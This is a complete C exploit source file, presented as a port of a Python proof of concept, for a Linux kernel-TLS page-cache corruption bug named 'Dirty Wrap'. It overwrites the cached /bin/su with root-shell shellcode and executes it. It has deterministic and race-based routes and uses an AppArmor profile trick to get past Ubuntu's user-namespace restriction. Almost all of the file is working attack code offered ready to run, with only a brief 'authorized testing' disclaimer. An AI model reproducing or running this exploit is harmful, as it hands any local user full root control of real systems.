/*
 * SPDX-License-Identifier: MIT
 * Copyright (c) 2026 Dan Maluma <danmaluma83@gmail.com>
 *
 * Dirty Wrap - a page cache corruption bug in the Linux tls module.
 * (C port of the original Python PoC)
 *
 * It overwrites the page-cache pages of a root-owned setuid binary (/bin/su) with
 * attacker chosen bytes by abusing sk_msg_clone()'s copy-cursor handling on the
 * software-kTLS send path. The write never marks the page dirty, so it is not
 * expected to reach disk; The exploit does no damage by itself but any program
 * that runs `su` next becomes root. Running `echo 3 > /proc/sys/vm/drop_caches`
 * (or ordinary eviction) restores the original file exactly.
 *
 * Two routes reach the same primitive:
 *  * deterministic - kernels >= 6.5 (those with splice_to_socket); tried first
 *  * race          - older kernels; a helper thread interleaves sends with the
 *                    splice to land the same scatterlist coalescing
 *
 * Run as an unprivileged user. On success it exec()s /bin/su, which now begins
 * with our shellcode and opens a root shell. For authorized testing only.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>

/* --- Linux socket option / flag constants -----------------------------------
 * The Linux ABI numbers are pinned here (they differ on other platforms, so we
 * don't rely on the host's headers for the ones the headers don't provide). */
#ifndef SOL_TCP
#define SOL_TCP       6          /* IPPROTO_TCP: setsockopt level for TCP opts */
#endif
#ifndef TCP_ULP
#define TCP_ULP       31         /* attach a kernel upper-layer protocol       */
#endif
#define SOL_TLS       282        /* setsockopt level for kTLS (linux/tls.h)    */
#define TLS_TX        1          /* install transmit-side crypto_info          */
#ifndef MSG_MORE
#define MSG_MORE      0x8000     /* "more data coming": hold the record open   */
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT  0x40       /* non-blocking recv                          */
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4          /* splice "more data coming"                  */
#endif

/* AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
 * cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes
 * (iv/key/salt/seq). The key never matters - the record is corrupted on
 * purpose, not decrypted. */
static const unsigned char tls_crypto_info[40] = {
    0x03, 0x03, 0x33
    /* ...37 zero bytes (implicit) ... */
};

/* 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
 * execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root. */
static const unsigned char payload[] = {
    0x31, 0xff,                                     /* xor edi, edi          */
    0x6a, 0x69, 0x58,                               /* push 0x69; pop rax    */
    0x0f, 0x05,                                     /* syscall -> setuid(0)  */
    0x31, 0xd2,                                     /* xor edx, edx          */
    0x52,                                           /* push rdx (NUL)        */
    0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
                                                    /* movabs rax,"/bin/sh\0"*/
    0x50,                                           /* push rax              */
    0x48, 0x89, 0xe7,                               /* mov rdi, rsp          */
    0x52,                                           /* push rdx (argv NULL)  */
    0x57,                                           /* push rdi  (argv[0])   */
    0x48, 0x89, 0xe6,                               /* mov rsi, rsp (argv)   */
    0x6a, 0x3b, 0x58,                               /* push 0x3b; pop rax    */
    0x0f, 0x05,                                     /* syscall -> execve     */
};
#define PAYLOAD_LEN (sizeof(payload) / sizeof(payload[0]))   /* == 34 */

#define TARGET "/bin/su"

#define PAGE_SIZE 4096

/* --- shared state ----------------------------------------------------------- */
static int target_fd = -1;
static int sock_fd   = -1;
static int sp_a      = -1;      /* source of the "adjacent" TCP bytes */
static int sp_b      = -1;
static int pipe_r    = -1;
static int pipe_w    = -1;
static off_t entry_off = 0;

/* Shared state between the main thread and the race-route helper:
 *   step        - handshake flag driving the helper
 *   payload_box - the bytes the helper should send                      */
static atomic_int step = 0;                 /* 0, 1, 2, 3, 4               */
static unsigned char payload_box[1 + PAGE_SIZE];
static size_t payload_box_len = 1;          /* starts as b"\x90"           */

/* One-byte iovec for the race route's vmsplice (iovec{base=buf, len=1}). */
static unsigned char gadget_buf[PAGE_SIZE];
static struct iovec gadget_iov = { .iov_base = gadget_buf, .iov_len = 1 };

/* --- race route helper thread ----------------------------------------------- */
/* Race route helper: send on `sock` when the main thread cues it. */
static void *race_sender(void *arg)
{
    (void)arg;
    for (;;) {
        int s = atomic_load_explicit(&step, memory_order_seq_cst);
        if (s == 1) {
            if (send(sock_fd, payload_box, 1, MSG_MORE) < 0) {
                perror("send (race helper)");
                exit(1);
            }
            atomic_store_explicit(&step, 2, memory_order_seq_cst);
        } else if (s == 3) {
            if (send(sock_fd, payload_box, payload_box_len, MSG_MORE) < 0) {
                perror("send (race helper)");
                exit(1);
            }
            atomic_store_explicit(&step, 4, memory_order_seq_cst);
        }
    }
    return NULL;                            /* daemon: never reached */
}

/* Index of the first payload byte not yet written, or -1 once fully written. */
static long first_wrong_byte(void)
{
    unsigned char cur[PAYLOAD_LEN];
    ssize_t r = pread(target_fd, cur, PAYLOAD_LEN, entry_off);
    if (r < 0) {
        perror("pread");
        exit(1);
    }
    for (size_t i = 0; i < PAYLOAD_LEN; i++) {
        if (i >= (size_t)r || cur[i] != payload[i])
            return (long)i;
    }
    return -1;
}

/* die() for the fatal paths - mirrors how an uncaught Python exception ends
 * the original script (error message + non-zero exit). */
static void die(const char *what)
{
    perror(what);
    exit(1);
}

static void check_eof(ssize_t r, ssize_t want, const char *what)
{
    if (r < 0)
        die(what);
    if (r != want) {
        fprintf(stderr, "%s: short %zd of %zd\n", what, r, want);
        exit(1);
    }
}

int main(void)
{
    pthread_t helper_tid;

    /* --- open the target and locate the code to overwrite ------------------- */
    target_fd = open(TARGET, O_RDONLY);
    if (target_fd < 0)
        die("open " TARGET);

    /* e_entry sits at offset 24 of the ELF64 header. For these (PIE) binaries
     * the entry virtual address doubles as the file offset of the first code
     * byte we patch, because the first PT_LOAD maps file offset 0 at vaddr 0. */
    unsigned char eb[8];
    check_eof(pread(target_fd, eb, 8, 24), 8, "pread (ELF entry)");
    entry_off = 0;
    for (int i = 0; i < 8; i++)                 /* little endian */
        entry_off |= (off_t)eb[i] << (8 * i);

    /* --- kTLS socket: loopback self-connect, then attach the TLS ULP -------- */
    sock_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (sock_fd < 0)
        die("socket");

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;                  /* bind(("", 0)) -> INADDR_ANY */
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons(0);
    if (bind(sock_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
        die("bind");
    socklen_t alen = sizeof(addr);
    if (getsockname(sock_fd, (struct sockaddr *)&addr, &alen) < 0)
        die("getsockname");
    if (connect(sock_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
        die("connect");

    /* Make tls.ko available even when it is not already loaded: create a bond
     * interface inside a fresh user+net namespace (this autoloads bonding,
     * which depends on - and so pulls in - tls). aa-exec runs it under the
     * "rpm" AppArmor profile to sidestep Ubuntu's unprivileged-userns
     * restriction; the "|| ..." falls back to a plain unshare on hosts where
     * AppArmor is not in the way. */
    {
        const char *unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null";
        char cmd[256];
        snprintf(cmd, sizeof(cmd), "aa-exec -p rpm %s || %s",
                 unshare_bond, unshare_bond);
        if (system(cmd) != 0) {
            /* os.system only reports the exit status; keep going either way. */
            fprintf(stderr, "system: unshare/bond probe exited non-zero\n");
        }
    }

    if (setsockopt(sock_fd, SOL_TCP, TCP_ULP, "tls", 3) < 0)
        die("setsockopt(TCP_ULP, \"tls\")");
    if (setsockopt(sock_fd, SOL_TLS, TLS_TX, tls_crypto_info,
                   sizeof(tls_crypto_info)) < 0)
        die("setsockopt(SOL_TLS, TLS_TX)");

    /* --- plumbing ------------------------------------------------------------ */
    {
        int pfd[2];
        if (pipe(pfd) < 0)
            die("pipe");
        pipe_r = pfd[0];
        pipe_w = pfd[1];
    }
    {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) < 0)
            die("socketpair");
        sp_a = sv[0];
        sp_b = sv[1];
    }

    if (pthread_create(&helper_tid, NULL, race_sender, NULL) != 0)
        die("pthread_create (race sender)");
    pthread_detach(helper_tid);

    /* --- main overwrite loop -------------------------------------------------- */
    int deterministic = 1;
    long pos = first_wrong_byte();
    while (pos >= 0) {
        /* Do at most one page's worth, and never straddle a page boundary. */
        size_t n = PAYLOAD_LEN - (size_t)pos;
        {
            size_t page_left = PAGE_SIZE -
                (size_t)((entry_off + pos) % PAGE_SIZE);
            if (n > page_left)
                n = page_left;
        }

        if (deterministic) {
            /* Splice the target's page-cache pages into a TLS record held open
             * with MSG_MORE, splice 16 adjacent TCP-sourced bytes so the next
             * clone coalesces instead of adding a new entry, then a MSG_MORE
             * send() whose payload lands on the stale copy cursor - i.e. onto
             * the file pages. */
            if (lseek(target_fd, entry_off + pos, SEEK_SET) == (off_t)-1)
                die("lseek");
            /* splice() failures are tolerated exactly as in the original
             * (ctypes calls are not checked); sends are fatal. */
            splice(target_fd, NULL, pipe_w, NULL, n, 0);
            splice(pipe_r, NULL, sock_fd, NULL, n, SPLICE_F_MORE);
            {
                unsigned char cs[16];
                memset(cs, 'C', sizeof(cs));
                if (send(sp_a, cs, sizeof(cs), 0) < 0)
                    die("send (adjacent bytes)");
            }
            splice(sp_b, NULL, pipe_w, NULL, 16, 0);
            splice(pipe_r, NULL, sock_fd, NULL, 16, SPLICE_F_MORE);
            if (send(sock_fd, payload + pos, n, MSG_MORE) < 0)
                die("send (payload)");
        } else {
            /* Race route for kernels without splice_to_socket: the helper
             * thread's two sends interleave with the splices to produce the
             * same coalescing. */
            if (n > 15)
                n = 15;
            size_t filler = 16 - n;
            payload_box[0] = 0x90;
            memcpy(payload_box + 1, payload + pos, n);
            payload_box_len = 1 + n;
            atomic_store_explicit(&step, 1, memory_order_seq_cst);
            while (atomic_load_explicit(&step, memory_order_seq_cst) != 2)
                ;                            /* busy-wait like the Python loop */
            {
                unsigned char cs[16];
                memset(cs, 'C', sizeof(cs));
                if (send(sp_a, cs, filler, 0) < 0)
                    die("send (adjacent bytes)");
            }
            if (lseek(target_fd, entry_off + pos, SEEK_SET) == (off_t)-1)
                die("lseek");
            splice(target_fd, NULL, pipe_w, NULL, n, 0);
            splice(sp_b, NULL, pipe_w, NULL, filler, 0);
            vmsplice(pipe_w, &gadget_iov, 1, 0);
            atomic_store_explicit(&step, 3, memory_order_seq_cst);
            splice(pipe_r, NULL, sock_fd, NULL, n + filler + 1, 0);
            while (atomic_load_explicit(&step, memory_order_seq_cst) != 4)
                ;
            atomic_store_explicit(&step, 0, memory_order_seq_cst);
        }

        /* Flush the record, then drain anything readable without blocking. */
        if (send(sock_fd, "Z", 1, 0) < 0)
            die("send (record flush)");
        {
            static unsigned char drain[1 << 20];
            /* Errors (e.g. EAGAIN) are ignored, like the try/except OSError. */
            (void)recv(sock_fd, drain, sizeof(drain), MSG_DONTWAIT);
        }

        /* If the deterministic route made no progress this pass, drop to the
         * race route. */
        long nxt = first_wrong_byte();
        if (deterministic && nxt == pos)
            deterministic = 0;
        pos = nxt;
    }

    /* /bin/su's page cache now begins with our shellcode; exec it to get root. */
    execl(TARGET, TARGET, (char *)NULL);
    /* execl only returns on failure. */
    die("execl " TARGET);
    return 1;
}
